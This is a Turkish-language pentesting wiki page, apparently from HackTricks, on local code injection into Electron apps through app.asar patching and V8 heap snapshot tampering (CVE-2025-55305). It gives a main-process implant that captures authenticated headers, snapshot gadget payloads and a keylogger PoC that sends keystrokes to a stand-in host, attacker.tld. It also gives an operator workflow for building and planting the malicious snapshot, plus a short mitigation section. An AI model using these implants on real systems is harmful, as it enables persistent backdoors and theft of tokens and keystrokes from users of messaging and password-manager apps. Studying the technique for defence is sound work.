# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Electron Yerel Kod Enjeksiyonu ve Anlık Görüntü Kurcalama

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Electron'da Yerel Kod Enjeksiyonu

Yerel olarak yüklenmiş bir Electron uygulamasını değiştirebilir veya araçlandırabilirseniz, rastgele JavaScript kodu çalıştırmasını sağlayabilirsiniz. Bkz.:


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

Yerel Node denetleyicisi veya Chromium DevTools hata ayıklama arayüzü için bkz. [Node denetleyicisi/CEF hata ayıklama suistimali](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>Sızma sonrası: ASAR/ana işlem implantları

Bir Electron uygulamasının kaynaklar dizinine **yazma erişimi** elde ederseniz, sızma sonrasında kullanabileceğiniz oldukça pratik bir yöntem **`app.asar` dosyasına yama uygulamak** (veya yüklediği JS giriş noktasını değiştirmek) ve kullanıcının uygulamayı yeniden başlatmasını beklemektir. Yalnızca oluşturucu sürecini etkileyen bir XSS'den farklı olarak, **ana süreçten** yüklenen kod uygulamanın **Node.js çalışma zamanında** çalışır; bu nedenle genellikle **dosya sistemine** erişebilir, komutlar başlatabilir, Electron API'lerini yakalayabilir ve kimliği doğrulanmış uygulama durumunu inceleyebilir.<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

Tipik iş akışı:

1. `app.asar` dosyasını çıkarın ve `package.json` (`main`) dosyasından veya mevcut başlatma mantığından gerçek önyükleme dosyasını belirleyin.
2. **Ana sürece** küçük bir yükleyici ekleyin (veya bir preload/ana süreç kancası kullanın) ve arşivi yeniden paketleyin.
3. Uygulamanın yeniden başlatılmasını bekleyin ve kullanıcı masaüstü uygulamasının kilidini açtıktan veya uygulamada kimliğini doğruladıktan sonra çalışma zamanı verilerini toplamak için implantı kullanın.

Asgari önyükleme yaması örneği:

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

Uygulamadaki pratik sonuçlar:

- **Güvenilir istemci verilerinin çalınması**: Masaüstü uygulaması kullanıcıya ait verilerin şifresini çözdüğünde veya verileri yüklediğinde implant bunları çalışma zamanından okuyabilir. Bu nedenle **E2EE mesajlaşma istemcileri** (Signal/Slack/Mattermost) ve **kasa/gizli bilgi yöneticileri** uç nokta katmanında hâlâ ilgi çekici hedeflerdir.
- **Oturum belirteci suistimali**: Electron implantları, çalışan istemciye açık olan uygulama çerezlerini, bearer belirteçlerini, istek başlıklarını, çalışma alanı dosyalarını veya depo kimlik bilgilerini çalabilir (örneğin, kimliği doğrulanmış VS Code uzantıları ya da Git entegrasyonları).
- **Kurbanın bağlamı üzerinden ilerleme**: Yaması uygulanmış bir uygulama, yalnızca ham belirteçleri dışarı sızdırmak yerine kurbanın IP adresini, TLS parmak izini ve uygulama oturumunu yeniden kullanarak istekleri kurbanın iş istasyonu üzerinden yönlendirebilir.

> [!NOTE]
> Hedefte **ASAR bütünlüğü** / **OnlyLoadAppFromAsar** veya güçlendirilmiş Electron **sigortaları** etkinse farklı bir yerel kod yükleme yöntemi (örneğin, sigorta suistimali veya anlık görüntü kurcalama) gerekebilir. Daha fazla yerel implant seçeneği ve sigorta ayrıntısı için macOS'e özgü enjeksiyon sayfasına bakın.

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>V8 yığın anlık görüntüsünü kurcalayarak yerel arka kapı yerleştirme (Electron/Chromium) – CVE-2025-55305

Electron ve Chromium tabanlı uygulamalar, her V8 izolatını (ana süreç, preload, oluşturucu) başlatmak için başlangıçta önceden oluşturulmuş bir V8 yığın anlık görüntüsünü (`v8_context_snapshot.bin` ve isteğe bağlı olarak `browser_v8_context_snapshot.bin`) serileştirmeden geri yükler. Electron'ın bütünlük sigortaları geçmişte bu anlık görüntüleri çalıştırılabilir içerik olarak değerlendirmediğinden, bunlar hem sigorta tabanlı bütünlük denetimlerinden hem de işletim sistemi kod imzalama kontrollerinden kaçıyordu. Sonuç olarak, kullanıcı tarafından yazılabilir bir yüklemedeki anlık görüntünün değiştirilmesi, imzalı ikili dosyaları veya ASAR'ı değiştirmeden uygulama içinde gizli ve kalıcı kod yürütme olanağı sağlıyordu.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>Önemli noktalar

- Bütünlük açığı: `EnableEmbeddedAsarIntegrityValidation` ve `OnlyLoadAppFromAsar`, ASAR içindeki uygulama JavaScript kodunu doğrular ancak V8 yığın anlık görüntülerini kapsamıyordu (CVE-2025-55305). Chromium da anlık görüntülerin bütünlüğünü denetlemez.<sup>[[3]](#references)[[4]](#references)</sup>
- Saldırı önkoşulları: Uygulamanın kurulum dizinine yerel dosya yazma yetkisi. Bu, Electron uygulamalarının veya Chromium tarayıcılarının kullanıcı tarafından yazılabilir konumlara kurulu olduğu sistemlerde yaygındır (ör. %AppData%\Local Windows’ta; macOS’ta bazı kısıtlamalarla /Applications).
- Etki: Sık kullanılan bir yerleşik öğenin (“gadget”) üzerine yazarak herhangi bir izole ortamda saldırganın JavaScript kodunun güvenilir biçimde çalıştırılması; böylece kalıcılık ve kod imzası doğrulamasından kaçınma sağlanır.
- Etkilenen alan: Electron uygulamaları (fuse’lar etkin olsa bile) ve kullanıcı tarafından yazılabilir konumlardaki snapshot’ları yükleyen Chromium tabanlı tarayıcılar.

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Chromium’u derlemeden kötü amaçlı snapshot oluşturma

- Bir yük JS’sini snapshot’a derlemek ve uygulamanın `v8_context_snapshot.bin` dosyasının üzerine yazmak için önceden derlenmiş `electron-mksnapshot` paketini kullanın.<sup>[[5]](#references)[[6]](#references)</sup>

`Array.isArray` çağrıldığında hata fırlatan asgari yük:

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>İzole ortama duyarlı yük yönlendirme (ana süreçte ve oluşturucuda farklı kod çalıştırma)

- Ana süreç algılama: `process.pid`, `process.binding()` veya `process.dlopen` gibi yalnızca Node.js’e özgü global’ler ana süreç izole ortamında bulunur.
- Tarayıcı/oluşturucu algılama: `alert` gibi yalnızca tarayıcıya özgü global’ler, belge bağlamında çalışırken kullanılabilir.

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>Ana süreçteki Node.js yeteneklerini bir kez yoklayan örnek gadget

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>Oluşturucu/tarayıcı bağlamındaki verileri çalmaya yönelik PoC (ör. Slack)

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>Operatör iş akışı

1) Yaygın bir yerleşik öğenin (ör. `Array.isArray`) üzerine yazan ve isteğe bağlı olarak izole ortama göre dallanan `payload.js` dosyasını yazın.
2) Hedef Electron ana sürümüyle eşleşen bir `electron-mksnapshot` ana sürümünü kullanarak snapshot’ı Chromium kaynak kodları olmadan derleyin:<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) Fuse ayarına göre hedef uygulamanın snapshot dosyalarının üzerine yazın:<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin` (ana olmayan süreçler ve ayrı tarayıcı snapshot fuse’u etkin değilse ana süreç tarafından kullanılır)
   - `browser_v8_context_snapshot.bin` (`LoadBrowserProcessSpecificV8Snapshot` etkin olduğunda ana süreç tarafından kullanılır)
4) Uygulamayı başlatın; seçilen yerleşik öğe her kullanıldığında gadget çalışır.

### <span class="translation-source-anchor" id="notes-and-considerations"></span>Notlar ve dikkat edilmesi gerekenler

- Bütünlük/imza denetimini atlatma: Kod imzası denetimleri snapshot dosyalarını yerel yürütülebilir dosya olarak değerlendirmez; ayrıca bunlar (geçmişte) Electron fuse’ları veya Chromium bütünlük denetimleri kapsamında değildi.
- Kalıcılık: Kullanıcı tarafından yazılabilir bir kurulumdaki snapshot’ı değiştirmek genellikle uygulama yeniden başlatıldığında da sürer ve imzalı, meşru bir uygulama gibi görünür.
- Chromium tarayıcıları: Aynı kurcalama yaklaşımı, kullanıcı tarafından yazılabilir konumlara kurulan Chrome ve türevleri için de geçerlidir. Chrome’da başka bütünlük önlemleri vardır; ancak fiziksel olarak yerel saldırılar açıkça tehdit modelinin dışında tutulur.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>Algılama ve azaltma önlemleri

- Snapshot’ları yürütülebilir içerik olarak değerlendirin ve bütünlük uygulamasına dahil edin (CVE-2025-55305 düzeltmesi).
- Yalnızca yöneticilerin yazabildiği kurulum konumlarını tercih edin; `v8_context_snapshot.bin` ve `browser_v8_context_snapshot.bin` dosyalarının karmalarını temel değer olarak kaydedip izleyin.
- Çalışma zamanının erken aşamalarındaki yerleşik işlevlerin üzerine yazılmasını ve beklenmeyen anlık görüntü değişikliklerini tespit edin; serileştirmeden çıkarılan anlık görüntüler beklenen değerlerle eşleşmediğinde uyarı verin.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [JS-Tap v3: JavaScript implantlarıyla uç noktada istismar sonrası faaliyetler](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [Signal, 1Password, Slack ve daha fazlasına yerel arka kapı eklemek için kod bütünlüğü denetimlerini atlatma](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Electron sigortaları](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Electron ASAR bütünlüğü](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [V8 özel başlangıç anlık görüntüleri](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium: İmzalanmamış kodun yüklenmesini devre dışı bırakma (CIG)](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [Chrome güvenlik SSS’si: fiziksel yerel saldırılar kapsam dışıdır](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
